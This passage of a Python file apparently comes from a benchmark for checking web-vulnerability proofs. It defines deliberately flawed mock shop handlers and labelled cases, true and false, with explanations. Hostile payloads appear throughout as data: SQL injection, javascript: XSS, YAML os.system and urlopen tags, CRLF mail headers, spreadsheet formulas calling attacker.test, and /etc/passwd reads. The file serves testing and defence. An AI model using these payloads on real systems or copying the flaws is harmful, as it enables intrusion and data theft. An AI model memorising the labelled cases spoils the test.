            return 500, f"sort: cannot read: '{name}': No such file or directory\n"

        return 200, '\n'.join(sorted(lists[name].split())) + '\n'

    def answer(served: Served, request: web.Request) -> web.Response:
        if request.path == '/':
            return front(served, 'Lists', *(f'/lists?file={name}' for name in lists))

        if request.path != '/lists':
            return noisy(served, '<h1>Page not found</h1>', 404)

        name = request.query.get('file', '')[:200]

        if not name or name.startswith('/') or '..' in name:
            return noisy(served, '<p>This is not the name of a list</p>', 400)

        code, text = output(name)

        return noisy(served, f'<h1>Sorted</h1><pre>{escaped(text)}</pre>', code)

    return answer


def practice_shell(_outside: Outside) -> Handler:
    """
    A course for beginners with a pretend shell: a handful of commands with
    answers written down beforehand.
    """

    answers = {
        'id':             'uid=1000(student) gid=1000(student) groups=1000(student)',
        'whoami':         'student',
        'pwd':            '/home/student',
        'ls':             'notes.txt  pictures',
        'cat notes.txt':  'Well done! Go on with lesson 3.',
        'date':           'Mon Jan  1 09:00:00 UTC 2024',
        'uname -a':       'Linux practice 6.1.0 x86_64 GNU/Linux',
    }

    def answer(served: Served, request: web.Request) -> web.Response:
        if request.path == '/':
            return front(served, 'Courses', '/learn')

        if request.path != '/learn':
            return noisy(served, '<h1>Page not found</h1>', 404)

        command = ' '.join(request.query.get('cmd', '')[:200].split())

        if not command:
            return noisy(served, f'<h1>Lesson 2: the shell</h1><p>This is a pretend shell for practice. It knows {", ".join(answers)} and echo.</p><form><input name="cmd"><button>Enter</button></form>')

        name = command.split(' ')[0]
        text = command[5:] if name == 'echo' else answers.get(command, f'{name}: command not found')

        return noisy(served, f'<pre>$ {escaped(command)}\n{escaped(text)}</pre><form><input name="cmd"><button>Enter</button></form>')

    return answer


def tries_by_device(per_address: Optional[int]) -> Any:
    """
    Three wrong passwords block a device, whose number the caller chooses.
    There may be a second limit, for the address, that no device lifts.
    """

    def build(_outside: Outside) -> Handler:
        devices: Dict[str, int] = {}
        addresses: Dict[str, int] = {}

        def answer(served: Served, request: web.Request) -> web.Response:
            if request.path == '/':
                return front(served, 'Garden shop', '/api/device', '/api/login', '/help/sign-in')

            if request.path == '/help/sign-in':
                text = 'After three wrong passwords a device is blocked for an hour.'

                if per_address:
                    text += f' After {per_address} wrong passwords for one address nobody can sign in with it for an hour, from any device.'

                return noisy(served, f'<h1>Signing in</h1><p>{text}</p>')

            if request.path == '/api/device':
                return reply(served, {'device': f'd-{mark(served)}'})

            if request.path != '/api/login':
                return unknown(served)

            if request.method != 'POST':
                return other_method(served)

            fields = fields_of(request)
            email, password, device = (str(fields.get(name, ''))[:100] for name in ('email', 'password', 'device'))
            email = email.strip().lower()

            if '@' not in email or not password or not device:
                return reply(served, {'error': 'email, password and device are needed'}, 422)

            if per_address and addresses.get(email, 0) >= per_address:
                return reply(served, {'error': 'too many wrong passwords for this address'}, 429)

            if devices.get(device, 0) >= 3:
                return reply(served, {'error': 'too many wrong passwords from this device'}, 429)

            if (email, password) == ('ann@shop.test', 'example-only'):
                return reply(served, {'state': 'signed in'})

            devices[device] = devices.get(device, 0) + 1
            addresses[email] = addresses.get(email, 0) + 1

            return reply(served, {'error': 'wrong password'}, 401)

        return answer

    return build


def script_answer(_outside: Outside) -> Handler:
    """
    The account data is also there as a script that hands it to a function
    of the caller's choice. Pages of any site may load scripts.
    """

    def answer(served: Served, request: web.Request) -> web.Response:
        who = visitor(request)

        if request.path == '/':
            return front(served, 'Garden shop', '/api/me', '/api/me.js?callback=show')

        if request.path not in ('/api/me', '/api/me.js'):
            return unknown(served)

        if not reads(request):
            return other_method(served)

        data = {'error': 'sign in first'} if who is None else {'id': who, **person(who)}

        if request.path == '/api/me':
            return reply(served, data, 401 if who is None else 200)

        name = request.query.get('callback', '')

        if not re.fullmatch(r'[A-Za-z_][\w.]{0,60}', name):
            return reply(served, {'error': 'callback must be the name of a function'}, 400)

        return web.Response(text=f'{name}({json.dumps(data)});', content_type='application/javascript')

    return answer


def yaml_lines(request: web.Request) -> Optional[List[Tuple[str, str]]]:
    """
    The entries of a flat YAML document, or nothing when it is not one.
    """

    rows = [line for line in request.get(BODY_TEXT, '').splitlines() if line.strip() and not line.lstrip().startswith('#') and line.strip() != '---']
    pairs = [re.fullmatch(r'([\w-]+):\s*(.*)', line) for line in rows]

    return [(found.group(1), found.group(2).strip()) for found in pairs if found] if rows and all(pairs) else None


def yaml_import(trusting: bool) -> Any:
    """
    Takes articles as YAML. The loader either knows the plain types only
    and refuses all others by name, or makes whatever a tag asks for.
    """

    def build(outside: Outside) -> Handler:
        async def made(tag: str, value: str) -> Any:
            if tag in ('!!str', '!!int', '!!float', '!!bool'):
                return value.strip('"\'')

            name = tag.removeprefix('!!')

            if not trusting or not name.startswith('python/object/apply:'):
                raise ValueError(f"could not determine a constructor for the tag 'tag:yaml.org,2002:{name[:120]}'")

            function = name.partition(':')[2]

            try:
                arguments = json.loads(value or '[]')

            except ValueError:
                arguments = None

            if not isinstance(arguments, list):
                raise ValueError('expected a sequence node')

            if function == 'os.getcwd':
                return '/srv/shop/import'

            if function == 'time.sleep' and arguments and isinstance(arguments[0], (int, float)):
                await asyncio.sleep(max(0, min(arguments[0], 5)))

                return None

            if function == 'os.system':
                return 0

            if function == 'urllib.request.urlopen' and arguments:
                if 'callbacks.test' not in str(arguments[0]):
                    raise ValueError('<urlopen error [Errno -2] Name or service not known>')

                outside.call_back(0.2)

                return '<http.client.HTTPResponse object>'

            raise ValueError(f"while constructing a Python object cannot find '{function[:80]}'")

        async def answer(served: Served, request: web.Request) -> web.Response:
            if request.path == '/':
                return front(served, 'Supplier access', '/api/articles')

            if request.path != '/api/articles':
                return unknown(served)

            if request.method != 'POST':
                return reply(served, {'format': 'name: Bench, price: 90 as YAML, one per line'}) if reads(request) else other_method(served)

            rows = yaml_lines(request)

            if rows is None:
                return reply(served, {'error': 'this is not a list of names and values'}, 400)

            article: Dict[str, Any] = {}

            for number, (name, value) in enumerate(rows, 1):
                tag, _, rest = value.partition(' ')

                try:
                    article[name] = await made(tag, rest.strip()) if tag.startswith('!') else value.strip('"\'')

                except ValueError as error:
                    return reply(served, {'error': str(error), 'line': number}, 400)

            return reply(served, {'article': article}, 201)

        return answer

    return build


def statements(last_wins: bool) -> Any:
    """
    Checks the first `account` in the address against the visitor. What is
    then loaded is the first one as well, or the last.
    """

    books = {'7': (120, 'chair, returned'), '8': (2210, 'salary')}

    def build(_outside: Outside) -> Handler:
        def answer(served: Served, request: web.Request) -> web.Response:
            who = visitor(request)

            if request.path == '/':
                return front(served, 'House bank', '/api/statement?account=7')

            if request.path != '/api/statement':
                return unknown(served)

            if not reads(request):
                return other_method(served)

            if who is None:
                return sign_in_first(served)

            asked_for = request.query.getall('account', [])

            if not asked_for:
                return reply(served, {'error': 'account is needed'}, 400)

            if asked_for[0] != who:
                return reply(served, {'error': 'this is not your account'}, 403)

            balance, entry = books.get(asked_for[-1 if last_wins else 0], (0, ''))

            return reply(served, {'balance': balance, 'currency': 'EUR', 'entries': [entry] if entry else []})

        return answer

    return build


def contact_mail(_outside: Outside) -> Handler:
    """
    Writes a mail to the office, head and text in one piece, with the
    subject as it came. The mail program reads the recipients from it.
    """

    mails: Dict[str, str] = {}

    def answer(served: Served, request: web.Request) -> web.Response:
        parts = path_of(request)

        if not parts:
            return front(served, 'Contact', '/api/contact')

        if parts[:2] != ['api', 'contact'] or len(parts) > 3:
            return unknown(served)

        if len(parts) == 2:
            if request.method != 'POST':
                return other_method(served)

            fields = fields_of(request)
            subject, text = str(fields.get('subject', ''))[:300], str(fields.get('text', ''))[:2000]

            if not subject.strip() or not text.strip():
                return reply(served, {'error': 'a subject and a text are needed'}, 422)

            mails[mark(served)] = f'From: web@shop.test\r\nTo: office@shop.test\r\nSubject: {subject}\r\n\r\n{text}\r\n'

            return reply(served, {'mail': mark(served)}, 202)

        if parts[2] not in mails:
            return unknown(served)

        mail = message_from_string(mails[parts[2]])
        recipients = [address for _, address in getaddresses([str(value) for name in ('To', 'Cc', 'Bcc') for value in mail.get_all(name, [])])]

        return reply(served, {'subject': str(mail['Subject']), 'delivered_to': recipients})

    return answer


def partner_sign_in(_outside: Outside) -> Handler:
    """
    Sends the code back to the site of the partner. The host must be the
    registered one; the path is up to the partner.
    """

    def answer(served: Served, request: web.Request) -> web.Response:
        if request.path == '/':
            return front(served, 'Sign in with the shop', '/oauth/authorize')

        if request.path != '/oauth/authorize':
            return unknown(served)

        if not reads(request):
            return other_method(served)

        if visitor(request) is None:
            return sign_in_first(served)

        if request.query.get('client_id') != 'planner':
            return reply(served, {'error': 'unknown client'}, 400)

        target = request.query.get('redirect_uri', '')

        try:
            address = urlsplit(target)
            right = address.scheme == 'https' and address.netloc == 'planner.test'

        except ValueError:
            right = False

        if not right or re.search(r'[\s\\#]', target):
            return reply(served, {'error': 'redirect_uri is not registered for this client'}, 400)

        joint = '&' if '?' in target else '?'

        return web.Response(status=302, headers={'Location': f'{target}{joint}code={mark(served)}&state={quote(request.query.get("state", "")[:80])}'})

    return answer


def coupon_basket(_outside: Outside) -> Handler:
    """
    The basket goes on showing a coupon after things were taken out. The
    order looks at the conditions of the coupon again.
    """

    prices = {'sofa': 200, 'lamp': 40, 'vase': 15}
    baskets: Dict[str, Dict[str, Any]] = {}

    def shown(number: str) -> Dict[str, Any]:
        basket = baskets[number]
        total = sum(prices[item] for item in basket['items'])
        discount = min(20, total) if basket['coupon'] else 0

        return {'basket': number, 'items': basket['items'], 'discount': discount, 'total': total - discount}

    def answer(served: Served, request: web.Request) -> web.Response:
        parts, who, fields = path_of(request), visitor(request), fields_of(request)

        if not parts:
            return front(served, 'Garden shop', '/api/baskets', '/help/coupons')

        if parts == ['help', 'coupons']:
            return noisy(served, '<h1>Coupons</h1><p>OVER100 takes 20 EUR off orders of 100 EUR and more.</p>')

        if parts[:2] != ['api', 'baskets'] or len(parts) > 5:
            return unknown(served)

        if who is None:
            return sign_in_first(served)

        if len(parts) == 2:
            if request.method != 'POST':
                return reply(served, {'baskets': [number for number, basket in baskets.items() if basket['owner'] == who]}) if reads(request) else other_method(served)

            items = fields.get('items')

            if not isinstance(items, list) or not 1 <= len(items) <= 20 or any(item not in list(prices) for item in items):
                return reply(served, {'error': f'items must be some of {", ".join(prices)}'}, 422)

            number = str(300 + served.count())
            baskets[number] = {'owner': who, 'items': items, 'coupon': False}

            return reply(served, shown(number), 201)

        number, basket = parts[2], baskets.get(parts[2])

        if basket is None or basket['owner'] != who:
            return unknown(served)

        full = sum(prices[item] for item in basket['items'])

        if len(parts) == 3 and reads(request):
            return reply(served, shown(number))

        if parts[3:] == ['coupon'] and request.method == 'POST':
            if fields.get('code') != 'OVER100':
                return reply(served, {'error': 'we do not know this coupon'}, 404)

            if full < 100:
                return reply(served, {'error': 'this coupon is for orders of 100 EUR and more'}, 422)

            basket['coupon'] = True

            return reply(served, shown(number))

        if len(parts) == 5 and parts[3] == 'items' and request.method == 'DELETE':
            if parts[4] not in basket['items']:
                return unknown(served)

            basket['items'].remove(parts[4])

            return reply(served, shown(number))

        if parts[3:] == ['order'] and request.method == 'POST':
            if not basket['items']:
                return reply(served, {'error': 'the basket is empty'}, 422)

            discount = 20 if basket['coupon'] and full >= 100 else 0
            notes = ['OVER100 was taken off: the order is below 100 EUR'] if basket['coupon'] and not discount else []

            return reply(served, {'order': f'o-{number}', 'discount': discount, 'charged': full - discount, 'notes': notes}, 201)

        return other_method(served) if len(parts) == 3 or parts[3:] in (['coupon'], ['order']) else unknown(served)

    return answer


def greeting_cards(_outside: Outside) -> Handler:
    """
    Cards may have placeholders from a short list. Anything else in braces
    stays as it was written.
    """

    def answer(served: Served, request: web.Request) -> web.Response:
        who = visitor(request)

        if request.path == '/':
            return front(served, 'Greeting cards', '/api/cards/preview', '/help/placeholders', '/contact')

        if request.path == '/contact':
            return noisy(served, '<h1>Contact</h1><p>Garden Shop Ltd, +995 322 010 200</p>')

        if request.path == '/help/placeholders':
            return noisy(served, '<h1>Placeholders</h1><p>{customer.name}, {shop.name} and {shop.phone} are filled in when the card is sent.</p>')

        if request.path != '/api/cards/preview':
            return unknown(served)

        if request.method != 'POST':
            return other_method(served)

        if who is None:
            return sign_in_first(served)

        text = str(fields_of(request).get('text', ''))[:1000]

        if not text:
            return reply(served, {'error': 'a text is needed'}, 422)

        values = {'customer.name': person(who)['name'], 'shop.name': 'Garden Shop Ltd', 'shop.phone': '+995 322 010 200'}

        return reply(served, {'card': re.sub(r'\{([^{}]*)\}', lambda found: values.get(found.group(1), found.group(0)), text)})

    return answer


def loose_settings(_outside: Outside) -> Handler:
    """
    Keeps any setting it is given under the name it has. The plan is kept
    elsewhere and is not a setting.
    """

    settings: Dict[str, Dict[str, Any]] = {}

    def answer(served: Served, request: web.Request) -> web.Response:
        who = visitor(request)

        if request.path == '/':
            return front(served, 'Reports', '/api/settings', '/api/plan', '/api/reports/yearly')

        if request.path not in ('/api/settings', '/api/plan', '/api/reports/yearly'):
            return unknown(served)

        if who is None:
            return sign_in_first(served)

        own = settings.setdefault(who, {'theme': 'light'})

        if request.path == '/api/settings' and request.method == 'PATCH':
            fields = fields_of(request)

            if not fields or len(fields) + len(own) > 40:
                return reply(served, {'error': 'nothing to change'}, 422)

            if 'plan' in fields:
                return reply(served, {'error': 'the plan is changed by ordering another one'}, 403)

            own.update(fields)

        elif not reads(request):
            return other_method(served)

        if request.path == '/api/plan':
            return reply(served, {'plan': 'free'})

        if request.path == '/api/reports/yearly':
            return reply(served, {'error': 'this report is part of the gold plan'}, 402)

        return reply(served, {'settings': own})

    return answer


def try_password(device: str) -> Dict[str, Any]:
    return post('/api/login', account='none', body_json={'email': 'ann@shop.test', 'password': 'guess-4182', 'device': device})


def order_steps() -> List[Dict[str, Any]]:
    return [
        {'request': post('/api/orders', account='7', body_json={'item': 'chair'}), 'extractors': [{'name': name, 'type': 'json', 'json_path': ['order']}]}
        for name in ('order', 'other')
    ]


def paying() -> Dict[str, Any]:
    return proof(
        post('/api/orders/{{order}}/pay', account='7', body_json={'amount': 90, 'currency': 'IDR'}), post('/api/orders/{{other}}/pay', account='7', body_json={'amount': 1, 'currency': 'EUR'}),
        status(200), word('"state": "paid"'), steps=order_steps(),
    )


def uploading() -> Dict[str, Any]:
    return proof(
        get('/files/{{shown}}/note.html', account='8'), get('/files/{{text}}/note.txt', account='8'), status(200), word('<script>alert(4182)</script>'), {'type': 'regex', 'regex': [r'(?i)content-type\W{1,6}text/html'], 'part': 'header'},
        steps=[
            {'request': post('/files', account='7', body_json={'name': f'note.{kind}', 'content': SCRIPT}), 'extractors': [{'name': name, 'type': 'regex', 'regex': ['/files/([0-9a-f]{16})/']}]}
            for name, kind in (('shown', 'html'), ('text', 'txt'))
        ],
    )


def framing() -> Dict[str, Any]:
    return proof(
        get('/account/close', account='7'), get('/account', account='7'), status(200), word('<form'), {'type': 'regex', 'regex': ['(?i)x-frame-options'], 'part': 'header', 'negative': True},
    )


def guessing() -> Dict[str, Any]:
    return proof(
        try_password('{{device}}'), try_password('phm-first'), status(401), word('wrong password'),
        steps=[
            *({'request': try_password('phm-first')} for _ in range(3)),
            {'request': get('/api/device', account='none'), 'extractors': [{'name': 'device', 'type': 'json', 'json_path': ['device']}]},
        ],
    )


CASES: Tuple[ProofCase, ...] = (
    ProofCase(
        'feed-on-another-port', 'The feed reader tells which services run on the server itself', False, 'The answer comes from a fixed list of ports that never carry web pages; it is the same for any host, and nothing is connected.',
        proof(
            post('/api/feeds', body_json={'url': 'http://127.0.0.1:22/feed.xml'}), post('/api/feeds', body_json={'url': 'http://127.0.0.1:8099/feed.xml'}), status(422), word('another protocol is spoken'),
        ), careful_reader,
    ),
    ProofCase(
        'courier-at-the-door', 'The user parameter goes into a directory filter and lets anybody work out the PIN of a colleague', True, 'A second condition in the name is evaluated: the right first digit finds the colleague and a wrong one does not.',
        proof(
            get('/present?user=ben.k)(pin=4*', account='none'), get('/present?user=ben.k)(pin=9*', account='none'), status(200), word('is in the house today'),
        ), reception,
    ),
    ProofCase(
        'customers-in-a-file', 'A file with the customers of the shop can be downloaded by anybody', True, 'The addresses and telephone numbers in it are those of the real accounts.',
        proof(get('/files/customers.sql', account='none'), get('/files/customer.sql', account='none'), status(200), word('INSERT INTO customers', 'pbkdf2$')), database_copy,
    ),
    ProofCase(
        'time-at-the-sign-in', 'The time the sign-in takes tells which addresses have an account', False, 'Every address of the company takes long, invented ones too, and accounts elsewhere do not. The control has another domain.',
        proof(
            post('/api/login', account='none', body_json={'email': 'ben@shop.test', 'password': 'guess-4182'}), post('/api/login', account='none', body_json={'email': 'nobody4471@mail.test', 'password': 'guess-4182'}),
            status(401), slower(0.4),
        ), slow_sign_in(staff_only=True),
    ),
    ProofCase(
        'coupon-after-the-sofa', 'A customer gets the discount for large orders on a small one', False, 'The basket still shows it, but the order checks the coupon again and charges the full price.',
        proof(
            get('/api/baskets/{{large}}', account='7'), get('/api/baskets/{{small}}', account='7'), status(200), word('"items": ["lamp"]', '"discount": 20'),
            steps=[
                {'request': post('/api/baskets', account='7', body_json={'items': ['sofa', 'lamp']}), 'extractors': [{'name': 'large', 'type': 'json', 'json_path': ['basket']}]},
                {'request': post('/api/baskets/{{large}}/coupon', account='7', body_json={'code': 'OVER100'})},
                {'request': {'method': 'DELETE', 'url': '$base/api/baskets/{{large}}/items/sofa', 'account': '7'}},
                {'request': post('/api/baskets', account='7', body_json={'items': ['lamp']}), 'extractors': [{'name': 'small', 'type': 'json', 'json_path': ['basket']}]},
            ],
        ), coupon_basket,
    ),
    ProofCase(
        'paid-in-rupiah', 'An order is settled for next to nothing by paying in a weak currency', True, 'The number is compared without the currency: the card is charged 90 rupiah for an order of 90 euro.',
        paying(), foreign_money(converts=False),
    ),
    ProofCase(
        'website-of-a-member', 'The website of a member runs script for whoever clicks on it', True, 'Any kind of address is accepted for the link, javascript: as well.',
        proof(
            get('/people/7', account='8'), get('/people/8', account='8'), status(200), word('<a href="javascript:alert(4182)">'),
            steps=[{'request': post('/profile', account='7', body_form={'website': 'javascript:alert(4182)'})}],
        ), member_pages,
    ),
    ProofCase(
        'error-in-the-cache', 'An error caused with a header is kept by the cache and served to all visitors', False, 'The article is broken for everybody, with or without the header; errors caused by the header are not kept.',
        proof(
            get('/news/winter-sale', account='none'), get('/news/spring', account='none'), status(500), word('Something went wrong'),
            steps=[{'request': get('/news/winter-sale', account='none', headers={'X-HTTP-Method-Override': 'DELETE'})}],
        ), news_site(keeps_all=False),
    ),
    ProofCase(
        'one-page-two-headers', 'The page that closes an account can be put into a frame by another site', False, 'It lacks the old header but has the newer rule, frame-ancestors, which forbids every frame.',
        framing(), closing_page(policy=True),
    ),
    ProofCase(
        'filter-for-later', 'A saved filter runs SQL that shows the orders of other customers', True, 'The text is stored safely and put into the query when the filter is used; a condition that is always true lifts the limit to the own orders.',
        proof(
            get('/api/filters/{{always}}/orders', account='7'), get('/api/filters/{{never}}/orders', account='7'), status(200), word('19 Mill Road'),
            steps=[
                {'request': post('/api/filters', account='7', body_json={'colour': "green' OR '1'='1"}), 'extractors': [{'name': 'always', 'type': 'json', 'json_path': ['filter']}]},
                {'request': post('/api/filters', account='7', body_json={'colour': "green' OR '1'='2"}), 'extractors': [{'name': 'never', 'type': 'json', 'json_path': ['filter']}]},
            ],
        ), saved_filters,
    ),
    ProofCase(
        'lesson-two', 'The cmd parameter runs shell commands on the server', False, 'It is a pretend shell for beginners with answers written down beforehand; nothing is run.',
        proof(get('/learn?cmd=id'), get('/learn?cmd=idx'), status(200), {'type': 'regex', 'regex': [r'uid=\d{1,5}\(\w{1,20}\) gid=\d{1,5}']}), practice_shell,
    ),
    ProofCase(
        'before-the-code', 'The password alone opens an account that is protected by a second factor', True, 'The token given out before the code works for the account as well.',
        proof(
            get('/api/account', account='none', headers={'Authorization': 'Bearer {{token}}'}), get('/api/account', account='none', headers={'Authorization': 'Bearer 0000000000'}), status(200), word('4 Garden Lane'),
            steps=[{'request': post('/api/login', account='none', body_json={'email': 'ann@shop.test', 'password': 'example-only'}), 'extractors': [{'name': 'token', 'type': 'json', 'json_path': ['token']}]}],
        ), second_factor,
    ),
    ProofCase(
        'expanded-seller', 'The expand parameter gives away private contact data of sellers', False, 'It is the legal notice of the seller, which has a public page with the same data.',
        proof(get('/api/offers/31?expand=seller', account='none'), get('/api/offers/31', account='none'), status(200), word('tom@lind-woodwork.test', '+995 322 010 440')), market_offers,
    ),
    ProofCase(
        'note-on-the-shelf', 'An uploaded file runs script on the site when somebody opens it', True, 'It is shown as a page of the site; the same content with another ending is only text.',
        uploading(), file_shelf(opens=True),
    ),
    ProofCase(
        'new-device-new-luck', 'A new device number lifts the limit on wrong passwords, so they can be guessed without end', False, 'There is a second limit for the address, which holds for all devices; the proof stops before it is reached.',
        guessing(), tries_by_device(per_address=12),
    ),
    ProofCase(
        'article-with-a-tag', 'The import of articles makes any Python object a file asks for, so a supplier can run code', True, 'The call named in the tag is made and reaches the address; the same address as plain text is left alone.',
        proof(
            post('/api/articles', headers=YAML, body=f'name: Bench\nprice: !!python/object/apply:urllib.request.urlopen ["{CALLBACK}"]\n'), post('/api/articles', headers=YAML, body=f'name: Bench\nprice: "{CALLBACK}"\n'),
            {'type': 'callback', 'callback': '$token'},
        ), yaml_import(trusting=True),
    ),
    ProofCase(
        'form-from-elsewhere', 'Any site can put things into the basket of a signed-in visitor', False, 'What comes from another site goes into a new basket of a stranger; the one of the visitor stays as it was.',
        proof(
            post('/basket', account='7', headers=FOREIGN, body_form={'item': 'lamp'}), post('/basket', account='7', headers=FOREIGN, body_form={'item': 'lamb'}), status(200), word('"items": ["lamp"]'),
        ), two_baskets,
    ),
    ProofCase(
        'account-named-twice', 'A second account parameter opens the statement of another customer', True, 'The first one is checked and the last one is loaded: the balance is that of account 8.',
        proof(get('/api/statement?account=7&account=8', account='7'), get('/api/statement?account=8', account='7'), status(200), word('"balance": 2210')), statements(last_wins=True),
    ),
    ProofCase(
        'setting-under-a-name', 'A customer gives themselves the gold plan by hiding it under __proto__', False, 'It is kept as a setting with an odd name; the plan is still the free one and the reports stay closed.',
        proof(
            {'method': 'PATCH', 'url': '$base/api/settings', 'account': '7', 'body_json': {'__proto__': {'plan': 'gold'}}}, {'method': 'PATCH', 'url': '$base/api/settings', 'account': '7', 'body_json': {'plan': 'gold'}},
            status(200), word('"plan": "gold"'),
        ), loose_settings,
    ),
    ProofCase(
        'number-of-the-visit', 'A visit prepared by somebody else gives them the account of whoever signs in with it', True, 'The number of the visit stays the same when signing in, so whoever made it can open the account.',
        proof(
            get('/account?visit={{prepared}}', account='none'), get('/account?visit={{unused}}', account='none'), status(200), word('ann@shop.test'),
            steps=[
                {'request': get('/start', account='none'), 'extractors': [{'name': 'prepared', 'type': 'regex', 'regex': ['visit=([0-9a-f]{24})']}]},
                {'request': get('/start', account='none'), 'extractors': [{'name': 'unused', 'type': 'regex', 'regex': ['visit=([0-9a-f]{24})']}]},
                {'request': post('/login?visit={{prepared}}', account='none', body_form={'email': 'ann@shop.test', 'password': 'example-only'})},
            ],
        ), numbered_visits,
    ),
    ProofCase(
        'subject-of-a-ticket', 'The subject of a ticket becomes a formula in the spreadsheet the support opens', False, 'The cell begins with an apostrophe, which makes it text.',
        proof(
            get('/api/tickets/export.csv?ticket={{formula}}', account='7'), get('/api/tickets/export.csv?ticket={{ordinary}}', account='7'), status(200), word('=HYPERLINK(""https://attacker.test""'),
            steps=[
                {'request': post('/api/tickets', account='7', body_json={'subject': '=HYPERLINK("https://attacker.test","Open")'}), 'extractors': [{'name': 'formula', 'type': 'json', 'json_path': ['ticket']}]},
                {'request': post('/api/tickets', account='7', body_json={'subject': 'Where is my lamp?'}), 'extractors': [{'name': 'ordinary', 'type': 'json', 'json_path': ['ticket']}]},
            ],
        ), ticket_export,
    ),
    ProofCase(
        'time-for-a-password', 'The sign-in takes longer for addresses that have an account', True, 'Only for those is a password compared; an unknown address of the same domain is refused at once, with the same words.',
        proof(
            post('/api/login', account='none', body_json={'email': 'ben@shop.test', 'password': 'guess-4182'}), post('/api/login', account='none', body_json={'email': 'nobody4471@shop.test', 'password': 'guess-4182'}),
            status(401), slower(0.4),
        ), slow_sign_in(staff_only=False),
    ),
    ProofCase(
        'percent-sign', 'The name parameter is put into the SQL and gives out the whole table', False, 'The value is bound; the percent sign stands for any letters in a search like this, and all parts are on a public page.',
        proof(get('/api/parts?name=%25', account='none'), get('/api/parts?name=x', account='none'), status(200), word('"count": 6', 'Valve')), spare_parts,
    ),
    ProofCase(
        'feed-from-next-door', 'The feed reader can be used to find services on the server itself', True, 'It connects to its own machine and tells what answers there; a port without a service refuses.',
        proof(
            post('/api/feeds', body_json={'url': 'http://127.0.0.1:6379/feed.xml'}), post('/api/feeds', body_json={'url': 'http://127.0.0.1:6380/feed.xml'}), status(422), word('the answer begins with'),
        ), feed_reader,
    ),
    ProofCase(
        'back-to-the-planner', 'The code for signing in with the shop is sent to a foreign site', False, 'The foreign name stands in the path; the host is the registered one, and any other is refused.',
        proof(
            get('/oauth/authorize?client_id=planner&state=5&redirect_uri=https%3A%2F%2Fplanner.test%2F%40attacker.test%2Fback', account='7'),
            get('/oauth/authorize?client_id=planner&state=5&redirect_uri=https%3A%2F%2Fattacker.test%2Fback', account='7'),
            status(302), {'type': 'regex', 'regex': [r'(?i)location\W{1,6}https://\S{0,30}@attacker\.test/\S{0,20}code='], 'part': 'header'},
        ), partner_sign_in,
    ),
    ProofCase(
        'subject-of-a-mail', 'The contact form sends mail to addresses the sender chooses', True, 'A line break in the subject begins another line of the head, which names a further recipient.',
        proof(
            get('/api/contact/{{broken}}', account='none'), get('/api/contact/{{straight}}', account='none'), status(200), word('"delivered_to": ["office@shop.test", "eve@attacker.test"]'),
            steps=[
                {'request': post('/api/contact', account='none', body_json={'subject': 'Hello\r\nBcc: eve@attacker.test', 'text': 'Hi'}), 'extractors': [{'name': 'broken', 'type': 'json', 'json_path': ['mail']}]},
                {'request': post('/api/contact', account='none', body_json={'subject': 'Hello Bcc: eve@attacker.test', 'text': 'Hi'}), 'extractors': [{'name': 'straight', 'type': 'json', 'json_path': ['mail']}]},
            ],
        ), contact_mail,
    ),
    ProofCase(
        'charged-in-rupiah', 'Paying in a weak currency settles an order for a fraction of its price', False, 'The amount is in euro whatever the card is charged in; the card pays 1.5 million rupiah.',
        paying(), foreign_money(converts=True),
    ),
    ProofCase(
        'token-of-a-neighbour', 'Another site can change the settings of a visitor in spite of the token in the form', True, 'A token given to one account is good for every other, so that of the attacker will do.',
        proof(
            post('/settings', account='7', headers=FOREIGN, body_form={'token': '{{token}}', 'email': 'eve@attacker.test'}), post('/settings', account='7', headers=FOREIGN, body_form={'token': '0' * 32, 'email': 'eve@attacker.test'}),
            status(200), word('Your settings are saved', 'value="eve@attacker.test"'),
            steps=[{'request': get('/settings', account='8'), 'extractors': [{'name': 'token', 'type': 'regex', 'regex': ['name="token" value="([0-9a-f]{32})"']}]}],
        ), settings_form,
    ),
    ProofCase(
        'article-of-a-kind', 'The import of articles builds Python objects from tags, which runs commands', False, 'The message is the refusal of a loader that knows plain types only; any unknown tag gets it.',
        proof(
            post('/api/articles', headers=YAML, body='name: Bench\nprice: !!python/object/apply:os.system ["id"]\n'), post('/api/articles', headers=YAML, body='name: Bench\nprice: 90\n'),
            status(400), word('constructor for the tag', 'python/object/apply:os.system'),
        ), yaml_import(trusting=False),
    ),
    ProofCase(
        'broken-for-the-next', 'One request with a strange header breaks a page for everybody who comes after', True, 'The error is kept under the plain address and served without the header; another address is not affected.',
        proof(
            get('/news/spring?v=phm-a', account='none'), get('/news/spring?v=phm-b', account='none'), status(500), word('Something went wrong'),
            steps=[{'request': get('/news/spring?v=phm-a', account='7', headers={'X-HTTP-Method-Override': 'DELETE'})}],
        ), news_site(keeps_all=True),
    ),
    ProofCase(
        'after-the-new-password', 'Sessions go on after the password is changed, so a thief stays signed in', False, 'Only the session that set the new password goes on; all others are ended.',
        proof(
            get('/api/account', account='none', headers={'Authorization': 'Bearer {{token}}'}), get('/api/account', account='none', headers={'Authorization': 'Bearer 0000000000'}), status(200), word('ann@shop.test'),
            steps=[
                {'request': post('/api/sessions', account='7'), 'extractors': [{'name': 'token', 'type': 'json', 'json_path': ['token']}]},
                {'request': post('/api/password', account='none', headers={'Authorization': 'Bearer {{token}}'}, body_json={'new': 'example-other'})},
            ],
        ), password_change,
    ),
    ProofCase(
        'list-with-a-dash', 'The file parameter is read as an option by a program on the server, which gives out system files', True, 'The program takes the names of its files from the file in the option and complains with its content; without the dashes it is only a name.',
        proof(
            get('/lists?file=--files0-from=/etc/passwd', account='none'), get('/lists?file=files0-from=/etc/passwd', account='none'), {'type': 'regex', 'regex': ['root:[^:]{0,5}:0:0:']},
        ), sorted_lists,
    ),
    ProofCase(
        'same-page-one-header', 'Another site can show the page that closes an account in a frame', True, 'Nothing forbids it there, and one click on the button is enough; the account page forbids it.',
        framing(), closing_page(policy=False),
    ),
    ProofCase(
        'card-with-braces', 'The text of a card is formatted with the objects of the server and gives out its settings', False, 'It is one of three documented placeholders, with the public number of the shop; anything else stays as written.',
        proof(
            post('/api/cards/preview', account='7', body_json={'text': 'Call {shop.phone}'}), post('/api/cards/preview', account='7', body_json={'text': 'Call {shop.phones}'}), status(200), word('Call +995 322 010 200'),
        ), greeting_cards,
    ),
    ProofCase(
        'latest-requests', 'The error page shows strangers the addresses other visitors open, with the codes in them', True, 'A code for a new password from the link of customer 8 stands on the page a guest gets.',
        proof(
            get('/orders/abc', account='none'), get('/orders/7001', account='none'), status(500), word('/reset?code=phm-4471-ben'),
            steps=[{'request': get('/reset?code=phm-4471-ben', account='8')}],
        ), talkative_error,
    ),
    ProofCase(
